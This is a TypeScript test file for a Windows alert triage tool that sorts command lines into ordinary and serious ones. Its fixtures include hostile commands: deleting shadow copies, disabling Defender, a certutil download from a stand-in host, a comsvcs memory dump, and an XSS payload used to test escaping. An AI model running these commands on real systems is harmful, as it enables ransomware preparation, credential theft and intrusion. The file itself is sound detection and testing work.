import assert from 'node:assert/strict'
import { access, readFile } from 'node:fs/promises'
import { before, test } from 'node:test'
import { Extractor } from '../src/engine/extract.ts'
import { programOf } from '../src/engine/events.ts'
import { Engine } from '../src/engine/verdict.ts'
import { loadCorpus } from '../src/pipeline/corpus.ts'
import { loadParts } from '../src/pipeline/knowledge.ts'
import { buildBehaviours, isTracked } from '../src/pipeline/ledger.ts'
import { loadReports } from '../src/pipeline/store.ts'
import { triageCard } from '../src/site/triage.ts'
import { zip } from '../src/site/zip.ts'
import { readAlert } from '../src/triage/alert.ts'
import { ticket, triage, type Desk, type Triage } from '../src/triage/assess.ts'
import { keyOf, merge, readDecisions, recall, type Decision } from '../src/triage/memory.ts'
import { Precedents, type Reported } from '../src/triage/precedent.ts'

const ready = await access('.cache/corpus/sigma').then(() => true, () => false)
const skip = ready ? false : 'run `npm run corpus` first'
let desk: Desk
let vocabulary = new Extractor([])
before(async () => {
  if (!ready) return
  const [corpus, reports, parts] = await Promise.all([loadCorpus(), loadReports(), loadParts()])
  const engine = new Engine(corpus.rules)
  const library = [...buildBehaviours(reports, engine, corpus).values()].filter(b => isTracked(b.artifact))
    .map((b): Reported => ({ id: b.id, kind: b.artifact.kind, platform: b.artifact.platform, text: b.artifact.raw, outcome: b.verdict.outcome, ...(b.artifact.program && { program: b.artifact.program }) }))
  desk = { engine, precedents: new Precedents(library), parts, microsoft: corpus.microsoft }
  vocabulary = new Extractor(corpus.programs)
})
const ask = (text: string, parent = ''): Triage => {
  const [input] = readAlert(text, vocabulary)
  assert.ok(input, `not read as a command: ${text}`)
  return triage(input.artifact, desk, parent || input.parent)
}

test('ordinary commands are never called serious', { skip }, () => {
  for (const command of [
    '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer --lang=en-US', 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule',
    'gpupdate.exe /target:computer /force', 'ipconfig /all', 'ping.exe 10.0.0.5', 'msiexec.exe /i "C:\\Windows\\ccmcache\\1a\\7z2301-x64.msi" /qn /norestart',
    'powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\\Program Files\\Contoso\\Agent\\inventory.ps1"', 'schtasks.exe /query /fo csv',
    'reg.exe query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" /v ProductName', 'net use Z: \\\\fileserver\\share', 'taskkill /im notepad.exe',
    'C:\\Windows\\System32\\rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL desk.cpl', 'git clone https://github.com/torvalds/linux.git',
    'docker run -d -p 80:80 nginx', 'npm install', 'sudo apt-get update', 'systemctl restart nginx', 'tar -czf /backup/home.tar.gz /home', 'cmd.exe /c dir C:\\',
    'robocopy D:\\data \\\\backup\\data /MIR /R:2', 'sc query wuauserv', 'ssh admin@10.0.0.4', 'netsh interface ip show config', 'wmic os get caption', 'powershell Get-Service',
  ]) assert.notEqual(ask(command).level, 'serious', command)
})

test('typical attacks are called serious', { skip }, () => {
  for (const [command, parent] of [
    ['vssadmin.exe delete shadows /all /quiet'], ['reg add "HKLM\\System\\CurrentControlSet\\Services\\WdFilter" /v "Start" /t REG_DWORD /d "4" /f'],
    ['certutil -urlcache -split -f http://203.0.113.9/a.exe C:\\Users\\Public\\a.exe'], ['cmd.exe /c whoami', 'w3wp.exe'], ['powershell.exe -ep bypass -c Get-Date', 'WINWORD.EXE'],
    ['rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Windows\\Temp\\l.dmp full'],
  ] as [string, string?][]) assert.equal(ask(command, parent).level, 'serious', command)
})

test('no answer calls a command safe, and every answer gives a reason or a next step', { skip }, () => {
  for (const command of ['ping.exe 10.0.0.5', 'foo.exe --bar', 'vssadmin.exe delete shadows /all /quiet']) {
    const result = ask(command)
    const text = ticket(result, () => [], 'abc', '2026-01-01')
    assert.doesNotMatch(text.replace(/does not make it safe/g, ''), /\bsafe\b/)
    assert.match(text, /\n- /)
  }
})

test('the parent decides rules that need it', { skip }, () => {
  const alone = ask('cmd.exe /c whoami').verdict.hits.length
  assert.ok(ask('cmd.exe /c whoami', 'C:\\Windows\\System32\\inetsrv\\w3wp.exe').verdict.hits.length > alone)
})

test('encoded text is never called the same command', { skip }, () => {
  const encoded = (text: string): string => `powershell.exe -nop -w hidden -enc ${Buffer.from(text, 'utf16le').toString('base64')}`
  const library = [{ id: 'a', kind: 'command' as const, platform: 'windows' as const, program: 'powershell.exe', text: encoded('Invoke-Something -Address one.example'), outcome: 'fires' as const }]
  assert.ok(new Precedents(library).find(encoded('Get-Service | Out-File C:\\services.txt'), 'powershell.exe').every(match => !match.same))
})

test('every note has a valid pattern and a plain sentence', async () => {
  for (const part of await loadParts()) {
    // An unquoted comma in the file would cut a sentence short and add a key.
    assert.deepEqual(Object.keys(part).filter(key => !['in', 'match', 'text', 'odd', 'ask'].includes(key)), [], part.text)
    new RegExp(part.match, 'i')
    if (part.in) new RegExp(part.in, 'i')
    assert.match(part.text, /^[A-Z].*\.$/, part.text)
    if (part.ask) assert.match(part.ask, /[.?]$/, part.ask)
  }
})

test('an alert is read as JSON, as event text and as labels', () => {
  const command = 'cmd.exe /c whoami'
  for (const text of [
    JSON.stringify({ DeviceName: 'a', ProcessCommandLine: command, InitiatingProcessFolderPath: 'C:\\Windows\\System32\\inetsrv\\w3wp.exe' }),
    `A new process has been created.\n\nProcess Information:\n\tNew Process Name:\tC:\\Windows\\System32\\cmd.exe\n\tCreator Process Name:\tC:\\Windows\\System32\\inetsrv\\w3wp.exe\n\tProcess Command Line:\t${command}`,
    `Process Create:\nImage: C:\\Windows\\System32\\cmd.exe\nCommandLine: ${command}\nParentImage: C:\\Windows\\System32\\inetsrv\\w3wp.exe`,
    `Command line\n${command}\nInitiating process\nw3wp.exe`,
  ]) {
    const [input] = readAlert(text, vocabulary)
    assert.equal(input?.artifact.raw, command, text)
    assert.equal(programOf(`"${input?.parent}"`), 'w3wp.exe', text)
  }
  assert.deepEqual(readAlert('The user said the computer was slow yesterday.', vocabulary), [])
})

const cmd = (raw: string, parent = '') => ({ raw, parent })
const decision = (raw: string, part: Partial<Decision> = {}): Decision => ({ raw, parent: '', answer: 'normal', note: '', date: '2026-01-02', ...part })

test('a saved answer covers the same command only', () => {
  const past = [decision('C:\\Users\\ann\\tool.exe --run 1234567')]
  assert.ok(recall(past, cmd('c:\\users\\bob\\tool.exe  --run 7654321')))
  assert.equal(recall(past, cmd('C:\\Users\\ann\\other.exe --run 1234567')), undefined)
  assert.notEqual(keyOf(cmd('powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A')), keyOf(cmd('powershell -enc SQBFAFgAIAAoAE4AZQB3AC0B')))
  const web = [decision('cmd.exe /c whoami', { parent: 'C:\\Windows\\System32\\inetsrv\\w3wp.exe' })]
  assert.ok(recall(web, cmd('cmd.exe /c whoami', 'W3WP.EXE')))
  assert.equal(recall(web, cmd('cmd.exe /c whoami', 'winword.exe')), undefined)
  assert.notEqual(keyOf(cmd('curl http://10.0.0.5/a')), keyOf(cmd('curl http://10.0.0.6/a')))
})

test('team files merge, and bad input is dropped', () => {
  const merged = merge([decision('a.exe'), decision('b.exe')], [decision('a.exe', { answer: 'bad' }), decision('b.exe', { date: '2025-01-01', note: 'old' })])
  assert.equal(recall(merged, cmd('a.exe'))?.answer, 'bad')
  assert.equal(recall(merged, cmd('b.exe'))?.note, '')
  assert.deepEqual(readDecisions('[{"raw":1},{"raw":"x","answer":"maybe","date":"2026-01-01"},null]'), [])
  assert.deepEqual(readDecisions('{}'), [])
})

test('the card and the ticket escape and defang what they are given', { skip }, () => {
  const result = ask('certutil.exe -urlcache -f http://evil.example/<img src=x onerror=alert(1)> C:\\Users\\Public\\a.exe')
  const html = triageCard(result, { root: './', commit: 'abc', seen: id => ({ id, text: '<img src=y>', title: '<img src=z>', url: 'https://a.example/', source: 's', date: '2026-01-01', more: 0 }), text: '"><img src=t>', live: true, decision: decision('<img src=q>', { note: '<img src=n>' }) })
  assert.doesNotMatch(html, /<img/)
  const text = ticket(result, () => [], 'abc', '2026-01-01')
  assert.match(text, /hxxp:\/\/evil\[\.\]example/)
  assert.doesNotMatch(text, /http:\/\/evil/)
})

test('the extension asks for the menu entry and nothing else', async () => {
  const manifest = JSON.parse(await readFile('extension/manifest.json', 'utf8'))
  assert.deepEqual(manifest.permissions, ['contextMenus'])
  assert.equal(manifest.host_permissions ?? manifest.content_scripts, undefined)
  assert.doesNotMatch(await readFile('extension/background.js', 'utf8'), /fetch|XMLHttp|executeScript|storage/)
})

test('the zip holds the files as they are', () => {
  const data = Buffer.from('hello')
  const file = zip([{ name: 'a.txt', data }])
  assert.equal(file.subarray(0, 4).toString('latin1'), 'PK\x03\x04')
  assert.equal(file.subarray(30 + 5, 30 + 5 + 5).toString(), 'hello')
  assert.equal(file.readUInt32LE(file.length - 6), file.indexOf('PK\x01\x02', 0, 'latin1'))
})
